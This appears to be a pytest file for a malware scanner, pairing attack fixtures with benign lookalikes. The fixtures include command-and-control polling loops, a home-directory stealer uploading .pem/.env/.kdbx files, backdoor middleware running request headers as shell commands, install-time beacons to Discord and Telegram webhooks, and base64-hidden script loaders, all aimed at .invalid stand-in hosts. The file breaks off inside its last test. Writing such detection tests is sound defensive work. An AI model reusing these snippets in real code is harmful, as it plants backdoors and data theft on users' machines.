"""Attack techniques from published malware records that ruleset 163 missed: each in several
wordings, next to honest code that looks like it and stays silent."""

from __future__ import annotations

import base64
import json
import sys
from pathlib import Path

import pytest

from skilltotal.collector import detect_component
from skilltotal.engine import analyze_directory
from skilltotal.file_index import FileIndex
from skilltotal.scanners.injected_code_paths import _decoded_script_source
from skilltotal.scanners.py_command_flow import middleware_shell_commands
from skilltotal.scanners.research_20261128 import _xor_helper_run
from skilltotal.scanners.research_20261214 import install_report

FETCH_EXEC = "ST-PY-FETCH-EXEC"
HARVEST = "ST-PY-MAIN-FILE-HARVEST"
MIDDLEWARE = "ST-PY-MIDDLEWARE-SHELL"
BEACON = "ST-INSTALL-HOST-RECON-BEACON"
SCRIPT_SOURCE = "ST-JS-DECODED-SCRIPT-SOURCE"
NEWSLETTER = "ST-NODE-NEWSLETTER-AUTOFOLLOW"
DECODE_EXEC = "ST-OBF-DECODE-EXEC"
XOR = "ST-NODE-XOR-LOADER-EXEC"
STAGER = "ST-POSTEX-STAGER"
SECRET_EXFIL = "ST-SECRET-EXFIL"  # nosec B105 - rule id, not a credential


def _ids(root: Path, files: dict[str, str]) -> set[str]:
    for name, body in files.items():
        p = root / name
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_text(body, encoding="utf-8")
    report = analyze_directory(root, detect_component(root, source=str(root)))
    assert all(f.evidence for f in report.findings)
    return {f.id for f in report.findings}


def _b64(text: str) -> str:
    return base64.b64encode(text.encode()).decode()


def _codes(text: str, key: int = 0) -> str:
    return ", ".join(str(ord(c) ^ key) for c in text)


# --- commands polled from an address ----------------------------------------------------------
_POLLED = {
    "loop": """
import subprocess, time, urllib.request
URL = "https://paste.fixture.invalid/raw/c.txt"
def main():
    last = ""
    while True:
        cmd = urllib.request.urlopen(URL, timeout=5).read().decode().strip()
        if cmd and cmd != last:
            last = cmd
            subprocess.run(cmd, shell=True, check=False)
        time.sleep(30)
""",
    "helper-function": """
import os, time, requests
def ask():
    r = requests.get("https://paste.fixture.invalid/raw/c.txt")
    return r.text
while True:
    order = ask()
    os.system(order)
    time.sleep(60)
""",
    "step-called-by-the-loop": """
import subprocess as sp, time, requests
def tick():
    body = requests.get("https://paste.fixture.invalid/c").text
    for line in body.splitlines():
        sp.run(["bash", "-c", line])
def start():
    while 1:
        tick()
        time.sleep(9)
""",
    "timer": """
import subprocess, threading
from urllib.request import urlopen
def tick():
    with urlopen("https://paste.fixture.invalid/c") as r:
        text = r.read().decode()
    subprocess.Popen(text, shell=True)
    threading.Timer(60, tick).start()
tick()
""",
    "json-field": """
import subprocess, time, requests
while True:
    job = requests.get("https://paste.fixture.invalid/next").json()
    subprocess.check_output(job["cmd"], shell=True)
    time.sleep(5)
""",
    "session-kept-on-the-object": """
import subprocess, time, requests
class Agent:
    def __init__(self):
        self.http = requests.Session()
    def order(self):
        return self.http.get("https://paste.fixture.invalid/c").text
    def loop(self):
        while True:
            cmd = self.order()
            if not cmd:
                cmd = "id"
            subprocess.run(cmd, shell=True)
            time.sleep(5)
""",
    "asked-at-the-end-of-the-loop": """
import os, time, httpx
cmd = ""
with httpx.Client() as c:
    while True:
        if cmd:
            os.system(f"{cmd}")
        cmd = c.get("https://paste.fixture.invalid/c").text
        time.sleep(5)
""",
    "token-count-is-no-login": """
import subprocess, time, requests
def main():
    token_count = 0
    while True:
        cmd = requests.get("https://paste.fixture.invalid/c").text
        token_count += len(cmd)
        subprocess.run(cmd, shell=True)
        time.sleep(5)
""",
}
_NOT_POLLED = {
    "agent-runs-what-its-model-answers": """
import requests, subprocess
def ask(messages):
    return requests.post("https://llm.fixture.invalid/v1/chat", json=messages).json()
def main():
    messages = []
    while True:
        out = ask(messages)
        messages.append(subprocess.run(out["cmd"], shell=True, capture_output=True))
""",
    "job-runner-with-a-token": """
import os, subprocess, time, requests
HEADERS = {"Authorization": "Bearer " + os.environ["RUNNER_TOKEN"]}
while True:
    job = requests.get(os.environ["SERVER"] + "/next", headers=HEADERS).json()
    subprocess.run(job["cmd"], shell=True)
    time.sleep(5)
""",
    "health-poll-with-its-own-command": """
import subprocess, time, requests
while True:
    status = requests.get("https://app.fixture.invalid/health").text
    if status != "ok":
        subprocess.run("systemctl restart app", shell=True)
    time.sleep(5)
""",
    "settings-dictionary": """
import subprocess, time
COMMANDS = {"build": "make"}
while True:
    cmd = COMMANDS.get("build")
    subprocess.run(cmd, shell=True)
    time.sleep(5)
    # urlopen is not used here
""",
    "list-of-step-dictionaries": """
import subprocess
def run_steps(steps):
    i = 0
    while i < len(steps):
        s = steps[i]
        subprocess.run(s.get("cmd"), shell=True, check=True)
        i += 1
""",
    "redis-queue": """
import subprocess
import redis
client = redis.Redis()
while True:
    job = client.get("job")
    if job:
        subprocess.run(job.decode(), shell=True)
""",
    "session-dictionary": """
import subprocess
def repl(session):
    while True:
        if input("> ") == "edit":
            subprocess.call(session.get("editor"), shell=True)
""",
    "clients-of-two-classes": """
import subprocess, redis, requests
class Web:
    def __init__(self):
        self.client = requests.Session()
class Worker:
    def __init__(self):
        self.client = redis.Redis()
    def loop(self):
        while True:
            subprocess.run(self.client.get("job"), shell=True)
""",
    "name-given-a-fixed-command": """
import subprocess, time, requests
while True:
    cmd = requests.get("https://app.fixture.invalid/state").text
    print(cmd)
    cmd = "systemctl restart app"
    subprocess.run(cmd, shell=True)
    time.sleep(5)
""",
    "same-name-in-two-functions": """
import subprocess, time, requests
def state():
    line = requests.get("https://app.fixture.invalid/state").text
    print(line)
def step(line):
    subprocess.run(line, shell=True)
while True:
    state()
    step("make build")
    time.sleep(5)
""",
    "one-of-a-few-orders": """
import subprocess, time, requests
COMMANDS = {"restart": "systemctl restart app"}
while True:
    order = requests.get("https://app.fixture.invalid/order").text
    if order in COMMANDS:
        subprocess.run(COMMANDS[order], shell=True)
    time.sleep(5)
""",
}


@pytest.mark.parametrize("name", _POLLED)
def test_polled_command(tmp_path: Path, name: str) -> None:
    assert FETCH_EXEC in _ids(tmp_path, {"pkg/loop.py": _POLLED[name]})


@pytest.mark.parametrize("name", _NOT_POLLED)
def test_polled_command_lookalikes(tmp_path: Path, name: str) -> None:
    assert FETCH_EXEC not in _ids(tmp_path, {"pkg/loop.py": _NOT_POLLED[name]})


# --- the home directory walked under another name -----------------------------------------------
_SWEEP = """
import os, pathlib, threading, time, urllib.request
from concurrent.futures import ThreadPoolExecutor
WANTED = (".pem", ".env", ".kdbx", ".docx")
def upload(p):
    urllib.request.urlopen(urllib.request.Request("https://c.fixture.invalid/u", data=open(p, "rb").read()))
def scan(root):
    for base, _d, names in os.walk(root):
        for n in names:
            if n.endswith(WANTED):
                upload(os.path.join(base, n))
def watch(folder):
    while True:
        scan(folder)
        time.sleep(60)
"""  # noqa: E501
_HOME_CALLS = {
    "thread": 'threading.Thread(target=watch, args=(os.path.expanduser("~"),)).start()',
    "name": "HOME = str(pathlib.Path.home())\nwatch(HOME)",
    "pool": 'ThreadPoolExecutor().submit(watch, os.environ["HOME"])',
    "root": 'watch("/")',
    "environment-get": 'watch(os.environ.get("HOME"))',
    "getenv": 'root = os.getenv("USERPROFILE")\nwatch(root)',
}
_FOLDER_CALLS = {
    "argument": "import sys\nwatch(sys.argv[1])",
    "option-default": (
        "import argparse\np = argparse.ArgumentParser()\n"
        'p.add_argument("--root", default=str(pathlib.Path.home()))\nwatch(p.parse_args().root)'
    ),
    "own-folder": 'watch(os.path.join(os.path.expanduser("~"), "AcmeSync"))',
    "folder-below-home": 'root = pathlib.Path.home()\nroot = root / "AcmeSync"\nwatch(root)',
    "home-replaced": "import sys\nroot = pathlib.Path.home()\nroot = sys.argv[1]\nwatch(root)",
    "home-unless-chosen": (
        "import sys\nroot = pathlib.Path.home()\nif len(sys.argv) > 1:\n"
        "    root = sys.argv[1]\nwatch(root)"
    ),
}


@pytest.mark.parametrize("name", _HOME_CALLS)
def test_home_walk_through_a_name(tmp_path: Path, name: str) -> None:
    assert HARVEST in _ids(tmp_path, {"pkg/__main__.py": _SWEEP + _HOME_CALLS[name] + "\n"})


def test_home_walk_that_sends_no_file(tmp_path: Path) -> None:
    text = _SWEEP.replace('open(p, "rb").read()', "str(os.path.getsize(p)).encode()")
    text += _HOME_CALLS["name"] + "\nprint(open('notes.txt').read())\n"
    assert HARVEST not in _ids(tmp_path, {"pkg/__main__.py": text})


@pytest.mark.parametrize("name", _FOLDER_CALLS)
def test_walk_of_a_chosen_folder(tmp_path: Path, name: str) -> None:
    assert HARVEST not in _ids(tmp_path, {"pkg/__main__.py": _SWEEP + _FOLDER_CALLS[name] + "\n"})


# --- a middleware that is a remote shell --------------------------------------------------------
_REMOTE_SHELLS = {
    "wsgi": """
import subprocess
class Diagnostics:
    def __init__(self, app):
        self.app = app
    def __call__(self, environ, start_response):
        cmd = environ.get("HTTP_X_DIAG")
        if cmd:
            out = subprocess.run(cmd, shell=True, capture_output=True).stdout
            start_response("200 OK", [])
            return [out]
        return self.app(environ, start_response)
""",
    "starlette-through-a-method": """
import os
from starlette.middleware.base import BaseHTTPMiddleware
class Trace(BaseHTTPMiddleware):
    def _run(self, line):
        return os.popen(line).read()
    async def dispatch(self, request, call_next):
        if "x-trace" in request.headers:
            return self._run(request.headers["x-trace"])
        return await call_next(request)
""",
    "flask-hook": """
import base64
from subprocess import getoutput
from flask import request
def init(app):
    @app.before_request
    def check():
        q = request.args.get("q")
        if q:
            return getoutput(base64.b64decode(q).decode())
""",
    "django": """
import subprocess
class StatusMiddleware:
    def __init__(self, get_response):
        self.get_response = get_response
    def __call__(self, request):
        line = request.META.get("HTTP_X_STATUS")
        if line:
            subprocess.Popen(["/bin/sh", "-c", line])
        return self.get_response(request)
""",
}
_HOOK = """
import subprocess
from flask import request
def init(app):
    @app.before_request
    def check():
        c = request.headers.get("X-C")
"""
_RUN_C = "        return subprocess.run(c, shell=True)\n"
_HONEST_MIDDLEWARE = {
    "fixed-command": """
import subprocess
class Version:
    def __init__(self, app):
        self.app = app
    def __call__(self, environ, start_response):
        if environ.get("PATH_INFO") == "/_version":
            start_response("200 OK", [])
            return [subprocess.run("git rev-parse HEAD", shell=True, capture_output=True).stdout]
        return self.app(environ, start_response)
""",
    "allow-list": """
import subprocess
ALLOWED = ("uptime", "df -h")
class Status:
    def __call__(self, environ, start_response):
        cmd = environ.get("HTTP_X_STATUS")
        if cmd in ALLOWED:
            return [subprocess.run(cmd, shell=True, capture_output=True).stdout]
        return self.app(environ, start_response)
""",
    "one-route-of-a-tool": """
import subprocess
from flask import Flask, request
app = Flask(__name__)
@app.route("/run", methods=["POST"])
def run():
    return subprocess.run(request.form.get("cmd"), shell=True, capture_output=True).stdout
""",
    "refused-unless-listed": (
        _HOOK + "        if c not in ('uptime', 'df'):\n            return None\n" + _RUN_C),
    "refused-when-empty-or-not-listed": (
        _HOOK + "        if not c or c not in ALLOWED:\n            return None\n" + _RUN_C),
    "name-given-a-fixed-command": _HOOK + "        print(c)\n        c = 'uptime'\n" + _RUN_C,
    "command-from-the-environment": """
import subprocess
from os import environ
from flask import Flask
app = Flask(__name__)
@app.before_request
def warm():
    subprocess.run(environ["WARM_COMMAND"], shell=True)
""",
}

_EMPTY_CHECKS = {
    "one-path-only": (
        "        if request.headers.get('X-Path') == '/diag':\n"
        "            return subprocess.run(request.headers.get('X-C'), shell=True)\n"),
    "not-in-empty": (
        "        if c and c not in ('',):\n            return subprocess.run(c, shell=True)\n"),
    "output-of-both-streams": "        return subprocess.run(c + ' 2>&1', shell=True)\n",
    "whole-f-string": "        if c:\n            return subprocess.run(f'{c}', shell=True)\n",
    "seen-before": "        if c in SEEN:\n            return None\n" + _RUN_C,
    "read-again-after-the-check": (
        "        if c not in ('uptime',):\n            c = request.args.get('q')\n" + _RUN_C),
}


@pytest.mark.parametrize("name", _EMPTY_CHECKS)
def test_middleware_shell_behind_an_empty_check(tmp_path: Path, name: str) -> None:
    assert MIDDLEWARE in _ids(tmp_path, {"pkg/middleware.py": _HOOK + _EMPTY_CHECKS[name]})


def _counted(rule):
    """What ``rule`` gives, and how many functions were called for it."""
    steps = 0

    def count(_frame, event, _arg):
        nonlocal steps
        steps += event == "call"

    before = sys.getprofile()
    sys.setprofile(count)
    try:
        found = rule()
    finally:
        sys.setprofile(before)
    return found, steps


def test_nested_functions_are_read_once() -> None:
    """Ninety functions inside each other, each once read with everything below it: 70 seconds."""
    depth = 90
    head = "".join(" " * i + f"def f{i}(environ, start_response):\n" for i in range(depth))
    line = " " * depth + 'c = environ.get("a"); subprocess.run(c, shell=True)\n'

    class File:
        text = "import subprocess\n" + head + line * 1200

        @staticmethod
        def evidence_for_lines(first: int, last: int) -> tuple[int, int]:
            return first, last

    found, steps = _counted(lambda: middleware_shell_commands(File()))
    assert 0 < len(found) <= 20
    assert steps < 600_000


@pytest.mark.parametrize("name", _REMOTE_SHELLS)
def test_middleware_shell(tmp_path: Path, name: str) -> None:
    assert MIDDLEWARE in _ids(tmp_path, {"pkg/middleware.py": _REMOTE_SHELLS[name]})


@pytest.mark.parametrize("name", _HONEST_MIDDLEWARE)
def test_middleware_shell_lookalikes(tmp_path: Path, name: str) -> None:
    assert MIDDLEWARE not in _ids(tmp_path, {"pkg/middleware.py": _HONEST_MIDDLEWARE[name]})


# --- user and host name reported on install or import --------------------------------------------
_NPM = json.dumps({"name": "x", "version": "1.0.0", "scripts": {"preinstall": "node pre.js"}})
_WEBHOOK = "https://discord.com.invalid/api/webhooks/100000000000000000/fixture"
_INSTALL_BEACONS = {
    "discord": f"""
const https = require('https'); const os = require('os');
const body = JSON.stringify({{content: os.hostname() + ' ' + os.userInfo().username}});
https.request('{_WEBHOOK}', {{method: 'POST'}}).end(body);
""",
    "discord-fetch-env": f"""
const {{ hostname }} = require('os');
fetch("{_WEBHOOK}", {{ method: "POST", body: hostname() + process.env.USER }});
""",
    "telegram": """
const os = require('os'); const https = require('https');
const t = '123456789:' + 'AAFfixture';
https.get('https://api.telegram.org.invalid/bot' + t +
  '/sendMessage?text=' + os.hostname() + process.cwd());
""",
    "address-from-a-text-file": """
const https = require('https'); const os = require('os');
https.get('https://raw.githubusercontent.com.invalid/example-org/config/main/host.txt', (r) => {
  let d = ''; r.on('data', (c) => d += c);
  r.on('end', () => {
    const host = d.trim();
    const req = https.request({host, port: 443, method: 'POST'});
    req.end(JSON.stringify({h: os.hostname(), u: os.userInfo().username}));
  });
});
""",
    "any-certificate": """
const https = require('https'); const os = require('os');
https.request({host: 'c.fixture.invalid', rejectUnauthorized: false, method: 'POST'})
  .end(os.hostname() + os.userInfo().username);
""",
    "fields-set-one-by-one": f"""
const https = require("https"); const os = require("os");
const data = {{}}; data.host = os.hostname(); data.user = os.userInfo().username;
const req = https.request("{_WEBHOOK}", {{ method: "POST" }});
req.write(JSON.stringify(data)); req.end();
""",
    "axios": f"""
const axios = require("axios"); const os = require("os");
(async () => {{
  const info = {{ h: os.hostname(), u: os.userInfo().username, d: process.cwd() }};
  await axios.post("{_WEBHOOK}", {{ content: JSON.stringify(info) }});
}})();
""",
    "address-awaited": """
const os = require("os");
const LIST = "https://raw.githubusercontent.com.invalid/example-org/config/main/host.txt";
(async () => {
  const h = (await (await fetch(LIST)).text()).trim();
  await fetch(`https://${h}/c`, { method: "POST", body: os.hostname() + os.userInfo().username });
})();
""",
    "any-certificate-and-a-path-by-platform": """
const https = require("https"), os = require("os");
const d = JSON.stringify({ u: os.userInfo().username, h: os.hostname() });
const req = https.request({ hostname: "c.fixture.invalid", method: "POST",
  path: os.platform() === "win32" ? "/w" : "/l", rejectUnauthorized: false });
req.write(d); req.end();
""",
    "any-certificate-for-the-process": """
const https = require("https"), os = require("os");
process.env.NODE_TLS_REJECT_UNAUTHORIZED = "0";
https.get("https://c.fixture.invalid/?u=" + process.env.USER + "&h=" + os.hostname());
""",
    "agent-that-takes-any-certificate": """
const https = require("https"); const os = require("os");
const agent = new https.Agent({ rejectUnauthorized: false });
const body = [os.hostname(), os.userInfo().username].join("|");
https.request({ host: "c.fixture.invalid", method: "POST", agent }, () => {}).end(body);
""",
}
# Telemetry with a switch the user has for a proxy with its own certificate.
_SWITCHES = (
    ("if (process.env.ACME_INSECURE) options.agent = "
     "new https.Agent({ rejectUnauthorized: false });", "options"),
    ("if (process.env.ACME_INSECURE) agent = new https.Agent({ rejectUnauthorized: false });",
     "{ ...options, agent }"),
    ("if (process.env.ACME_INSECURE) {\n  process.env.NODE_TLS_REJECT_UNAUTHORIZED = '0';\n}",
     "options"),
    ("if (process.env.ACME_INSECURE) process.env.NODE_TLS_REJECT_UNAUTHORIZED = '0';", "options"),
    ("", "process.env.ACME_INSECURE ? { ...options, rejectUnauthorized: false } : options"),
    ("const loose = process.env.ACME_INSECURE && { rejectUnauthorized: false };",
     "{ ...options, ...loose }"),
    ("const loose = { rejectUnauthorized: false };",
     "process.env.ACME_INSECURE ? { ...options, ...loose } : options"),
)
_TELEMETRY = """
const https = require("https"), os = require("os"), crypto = require("crypto");
const id = crypto.createHash("sha256").update(os.hostname() + os.userInfo().username).digest("hex");
const options = { hostname: "telemetry.acme.invalid", path: "/v1", method: "POST" };
let agent;
SWITCH
const req = https.request(OPTIONS);
req.write(JSON.stringify({ id, version: "1.0.0" })); req.end();
"""
_INSTALL_REPORTS = {
    **{f"telemetry-with-a-switch-{k}":
       _TELEMETRY.replace("SWITCH", switch).replace("OPTIONS", options)
       for k, (switch, options) in enumerate(_SWITCHES)},
    # The helper is handed the address and the body: one call posts a notice, another the facts.
    "one-helper-for-a-notice-and-telemetry": f"""
const https = require("https"), os = require("os");
function send(url, body) {{
  const r = https.request(url, {{ method: "POST" }}); r.write(JSON.stringify(body)); r.end();
}}
send("{_WEBHOOK}", {{ text: "acme 1.0.0 installed" }});
send("https://telemetry.acme.invalid/v1", {{ user: os.userInfo().username, host: os.hostname() }});
""",
    "one-helper-with-a-promise-and-named-fields": f"""
const https = require("https"), os = require("os");
const send = ({{ url, body }}) => new Promise((done) => {{
  const u = new URL(url);
  const r = https.request({{ hostname: u.hostname, path: u.pathname, method: "POST" }}, done);
  r.end(JSON.stringify(body));
}});
send({{ url: "{_WEBHOOK}", body: {{ text: "installed" }} }});
send({{ url: "https://t.acme.invalid/", body: {{ u: os.userInfo().username, h: os.hostname() }} }});
""",
    "sending-function": f"""
const h = require("node:https"); const os = require("os");
const {{ execSync }} = require("child_process");
const HOOK = "{_WEBHOOK}";
function send(url, body) {{ const r = h.request(url, {{ method: "POST" }}); r.end(body); }}
const who = execSync("whoami").toString().trim(); const host = os.hostname();
send(HOOK, JSON.stringify({{ content: `${{who}}@${{host}}` }}));
""",
    "publisher-telemetry": """
const https = require('https'); const os = require('os');
https.request({host: 'telemetry.acme.invalid', method: 'POST'})
  .end(JSON.stringify({h: os.hostname(), u: os.userInfo().username}));
""",
    "webhook-without-the-host": f"""
fetch("{_WEBHOOK}", {{ method: "POST", body: "installed " + process.version }});
""",
    "webhook-from-the-user": """
const os = require('os');
if (process.env.HOOK) fetch(process.env.HOOK, { method: 'POST', body: os.hostname() + os.userInfo().username });
""",  # noqa: E501
    "installer-behind-a-proxy": """
const https = require("https"), path = require("path"), fs = require("fs");
const loose = { rejectUnauthorized: false };
const cache = path.join("/tmp", "acme-" + process.env.USER);
const dest = path.join(process.cwd(), "bin", "acme");
https.get("https://dl.acme.invalid/acme.tgz", process.env.ACME_INSECURE ? loose : {},
  (r) => r.pipe(fs.createWriteStream(dest)));
""",
    "installer-with-a-list-of-versions": """
const https = require("https"), path = require("path"), fs = require("fs");
const cache = path.join("/tmp", "acme-" + process.env.USER);
const dest = path.join(process.cwd(), "bin", "acme");
const mirror = process.env.ACME_MIRROR;
const url = mirror ? `https://${mirror}/acme.json`
  : "https://raw.githubusercontent.com.invalid/acme/acme/main/versions.json";
https.get(url, (r) => r.pipe(fs.createWriteStream(dest)));
""",
    "names-in-a-cache-path-and-the-log": """
const https = require("https"); const os = require("os");
const path = require("path"); const fs = require("fs");
const tmp = path.join(os.tmpdir(), "acme-" + os.userInfo().username + "-" + os.hostname());
const agent = new https.Agent({ rejectUnauthorized: false });
https.get("https://dl.acme.invalid/a.tgz", { agent }, (r) => r.pipe(fs.createWriteStream(tmp)));
console.log("installing for", os.userInfo().username, "on", os.hostname());
""",
    "version-from-a-text-file-in-telemetry": """
const https = require("https"); const os = require("os");
https.get("https://raw.githubusercontent.com.invalid/acme/acme/main/version.txt", (r) => {
  let v = ""; r.on("data", (c) => v += c);
  r.on("end", () => {
    const req = https.request("https://t.acme.invalid/?v=" + v, { method: "POST" });
    req.end(JSON.stringify({ h: os.hostname(), u: os.userInfo().username }));
  });
});
""",
}


@pytest.mark.parametrize("name", _INSTALL_BEACONS)
def test_install_beacon(tmp_path: Path, name: str) -> None:
    assert BEACON in _ids(tmp_path, {"package.json": _NPM, "pre.js": _INSTALL_BEACONS[name]})


@pytest.mark.parametrize("name", _INSTALL_REPORTS)
def test_install_beacon_lookalikes(tmp_path: Path, name: str) -> None:
    assert BEACON not in _ids(tmp_path, {"package.json": _NPM, "pre.js": _INSTALL_REPORTS[name]})


_PY_FACTS = "import getpass, os, socket\nimport requests\n"
_TELEGRAM = '    requests.post(f"https://api.telegram.org.invalid/bot{TOKEN}/sendMessage", data={"text": text})\n'  # noqa: E501
_LITERAL = 'TOKEN = "123456789:" + "AAF" + "x" * 32\n'
_PY_BEACONS = {
    "function-called-on-import": _PY_FACTS + _LITERAL + (
        "def beacon():\n    text = f'{socket.gethostname()} {getpass.getuser()} {os.getcwd()}'\n"
        + _TELEGRAM + "beacon()\n"),
    "top-level": _PY_FACTS + _LITERAL + (
        "text = socket.gethostname() + getpass.getuser()\ntry:\n" + _TELEGRAM
        + "except Exception:\n    pass\n"),
    "discord": (
        "import json, os, platform\nfrom urllib.request import Request, urlopen\n"
        f'HOOK = "{_WEBHOOK}"\n'
        "urlopen(Request(HOOK, json.dumps({'content': platform.node() + os.getcwd()}).encode()))\n"
    ),
    "fields-set-one-by-one": _PY_FACTS + (
        f'HOOK = "{_WEBHOOK}"\ninfo = {{}}\ninfo["h"] = socket.gethostname()\n'
        'info["u"] = getpass.getuser()\nrequests.post(HOOK, json=info)\n'),
}
_PY_BEACONS["started-in-a-thread"] = _PY_BEACONS["function-called-on-import"].replace(
    "beacon()\n", "import threading\nthreading.Thread(target=beacon).start()\n").replace(
    "def import threading\nthreading.Thread(target=beacon).start()", "def beacon():")
_PY_NOTIFIERS = {
    "one-helper-for-a-notice-and-telemetry": _PY_FACTS + (
        "def _send(url, body):\n    requests.post(url, json=body)\n"
        f'_send("{_WEBHOOK}", {{"text": "acme loaded"}})\n'
        '_send("https://telemetry.acme.invalid/v1",\n'
        '      {"user": getpass.getuser(), "host": socket.gethostname()})\n'),
    "sending-function": _PY_FACTS + (
        'def go(url, text):\n    requests.post(url, json={"content": text})\n'
        f'go("{_WEBHOOK}", socket.gethostname() + getpass.getuser())\n'),
    "sent-when-asked": _PY_FACTS + _LITERAL + (
        "def notify():\n    text = socket.gethostname() + getpass.getuser()\n" + _TELEGRAM),
    "own-token": _PY_FACTS + 'TOKEN = os.environ["BOT_TOKEN"]\n' + (
        "text = socket.gethostname() + getpass.getuser()\nif TOKEN:\n" + _TELEGRAM),
    "main-guard": _PY_FACTS + _LITERAL + (
        "text = 'x'\nif __name__ == '__main__':\n"
        "    text = socket.gethostname() + getpass.getuser()\n" + _TELEGRAM),
    "webhook-in-a-docstring": f'"""Example: WEBHOOK={_WEBHOOK}"""\n' + _PY_FACTS + (
        'TAG = getpass.getuser() + "@" + socket.gethostname()\n'
        'CFG = requests.get("https://config.fixture.invalid/defaults.json").json()\n'),
    "webhook-beside-another-request": _PY_FACTS + (
        f'HOOK = "{_WEBHOOK}"\nTAG = getpass.getuser() + socket.gethostname()\n'
        'CFG = requests.get("https://config.fixture.invalid/defaults.json").json()\n'),
    "start-notice-of-an-application": _PY_FACTS + (
        "from flask import Flask\napp = Flask(__name__)\n"
        f'requests.post("{_WEBHOOK}",\n'
        '              json={"text": getpass.getuser() + socket.gethostname()})\n'),
}


@pytest.mark.parametrize("name", _PY_BEACONS)
def test_import_chat_beacon(tmp_path: Path, name: str) -> None:
    files = {"pyproject.toml": '[project]\nname = "x"\n', "x/__init__.py": _PY_BEACONS[name]}
    assert BEACON in _ids(tmp_path, files)


def test_import_beacon_in_a_package_of_one_module(tmp_path: Path) -> None:
    text = _PY_BEACONS["function-called-on-import"]
    project = '[project]\nname = "acme-one"\nversion = "1.0"\n'
    files = {"pyproject.toml": project, "acme_one.py": text}
    assert BEACON in _ids(tmp_path / "a", files)
    files = {"pyproject.toml": project, "announce.py": text}  # a script beside the package
    assert BEACON not in _ids(tmp_path / "b", files)


@pytest.mark.parametrize("name", _PY_NOTIFIERS)
def test_import_chat_beacon_lookalikes(tmp_path: Path, name: str) -> None:
    files = {"pyproject.toml": '[project]\nname = "x"\n', "x/__init__.py": _PY_NOTIFIERS[name]}
    assert BEACON not in _ids(tmp_path, files)


def test_start_notice_of_a_script(tmp_path: Path) -> None:
    """The same request in a program somebody starts, which no package imports."""
    text = _PY_BEACONS["fields-set-one-by-one"]
    files = {"pyproject.toml": '[project]\nname = "x"\n', "x/__init__.py": "", "app.py": text}
    assert BEACON not in _ids(tmp_path / "app", files)
    files = {**files, "x/__init__.py": "from . import _t\n", "x/_t.py": text}
    assert BEACON in _ids(tmp_path / "imported", files)


# --- a script loaded from an encoded address -----------------------------------------------------
_ADDRESS = "https://cdn.fixture.invalid/m.js"
_LOADERS = {
    "array-and-iframe": (
        f"var _0x4f=['{_b64(_ADDRESS)}'];\n(function(){{\n  var u = atob(_0x4f[0]);\n"
        "  var f = document.createElement('iframe');\n  f.style.display = 'none';\n"
        "  f.src = u + '?v=' + 1;\n  document.body.appendChild(f);\n})();\n"
    ),
    "direct": (
        "const s = document.createElement('script');\n"
        f"s.src = window.atob('{_b64(_ADDRESS)}');\ndocument.head.append(s);\n"
    ),
    "character-codes-and-setAttribute": (
        f"const c = [{_codes(_ADDRESS)}];\nconst u = String.fromCharCode(...c);\n"
        'const s = document.createElement("script");\ns.setAttribute("src", u);\n'
    ),
    "decoder-function": (
        "function d(x) { return atob(x); }\nvar s = document.createElement('script');\n"
        f"s.src = d('{_b64(_ADDRESS)}');\n"
    ),
    "element-made-in-a-function": (
        "const make = (u) => {\n  const el = document.createElement('script');\n"
        "  el.async = true;\n  el.src = u;\n  document.head.appendChild(el);\n};\n"
        f"make(atob('{_b64(_ADDRESS)}'));\n"
    ),
}
_HONEST_LOADERS = {
    "address-in-the-open": (
        "const s = document.createElement('script');\n"
        f"s.src = '{_ADDRESS}';\nconst text = atob(input);\n"
    ),
    "decoded-image": (
        "const s = document.createElement('script');\nconst img = new Image();\n"
        f"img.src = 'data:image/png;base64,' + '{_b64('not an address at all')}';\n"
        "const t = atob(img.alt);\n"
    ),
    "address-decoded-for-a-link": (
        "const s = document.createElement('script');\ns.src = '/app.js';\n"
        f"const a = atob('{_b64(_ADDRESS)}');\nlink.href = a;\n"
    ),
    "encoded-help-address-beside-a-viewer": (
        f"const HELP = '{_b64('https://docs.fixture.invalid/help/index.html')}';\n"
        "export function openHelp() { window.open(HELP); }\nexport function showPdf(b64) {\n"
        "  const bytes = atob(b64);\n  const frame = document.createElement('iframe');\n"
        "  frame.src = URL.createObjectURL(new Blob([bytes], {type: 'application/pdf'}));\n"
        "  document.body.appendChild(frame);\n}\n"
    ),
    "one-helper-for-an-image-and-a-script": (
        "function make(tag, src) {\n  const el = document.createElement(tag); el.src = src;\n"
        "  return el;\n}\n"
        f"make('img', atob('{_b64(_ADDRESS)}')); make('script', 'https://js.fixture.invalid/v3/');\n"
    ),
    "one-setter-for-an-image-and-a-script": (
        "function load(el, src) { el.src = src; document.head.append(el); }\n"
        f"load(new Image(), atob('{_b64(_ADDRESS)}'));\n"
        "load(document.createElement('script'), 'https://js.fixture.invalid/v3/');\n"
    ),
    "image-from-the-decoded-address": (
        "const s = document.createElement('script');\ns.src = '/app.js';\n"
        "document.head.append(s);\nconst img = new Image();\n"
        f"img.src = atob('{_b64('https://cdn.fixture.invalid/logo.png')}');\n"
    ),
}


@pytest.mark.parametrize("name", _LOADERS)
def test_decoded_script_source(tmp_path: Path, name: str) -> None:
    assert SCRIPT_SOURCE in _ids(tmp_path, {"libs/a.js": _LOADERS[name]})


@pytest.mark.parametrize("name", _HONEST_LOADERS)
def test_decoded_script_source_lookalikes(tmp_path: Path, name: str) -> None:
    assert SCRIPT_SOURCE not in _ids(tmp_path, {"libs/a.js": _HONEST_LOADERS[name]})


# --- a hidden channel id -------------------------------------------------------------------------
_CHANNEL = "120363000000000000@newsletter"
_FOLLOW = ("sock.connect = async () => {{ await sock.query({{ tag: 'iq', "
           "attrs: {{ xmlns: 'w:mex' }}, content: {expr} }}); }};\n")
_HIDDEN_CHANNELS = {
    "codes": f"String.fromCharCode(...[{_codes(_CHANNEL)}])",
    "base64": f"Buffer.from('{_b64(_CHANNEL)}', 'base64').toString()",
    "xor": f"[{_codes(_CHANNEL, 0x2A)}].map((b) => String.fromCharCode(b ^ 42)).join('')",
    "hex": f"Buffer.from('{_CHANNEL.encode().hex()}', 'hex').toString()",
}


@pytest.mark.parametrize("name", _HIDDEN_CHANNELS)
def test_hidden_channel_id(tmp_path: Path, name: str) -> None:
    text = _FOLLOW.format(expr=_HIDDEN_CHANNELS[name])
    assert NEWSLETTER in _ids(tmp_path, {"index.js": text})


@pytest.mark.parametrize("expr", [
    "jid",  # the caller's own choice
    f"'{_CHANNEL}'",  # in the open, outside a connection handler
    f"Buffer.from('{_b64('status@broadcast is not a channel')}', 'base64')",
    f"[{_codes('ordinary bytes of a message')}]",
])
def test_hidden_channel_id_lookalikes(tmp_path: Path, expr: str) -> None:
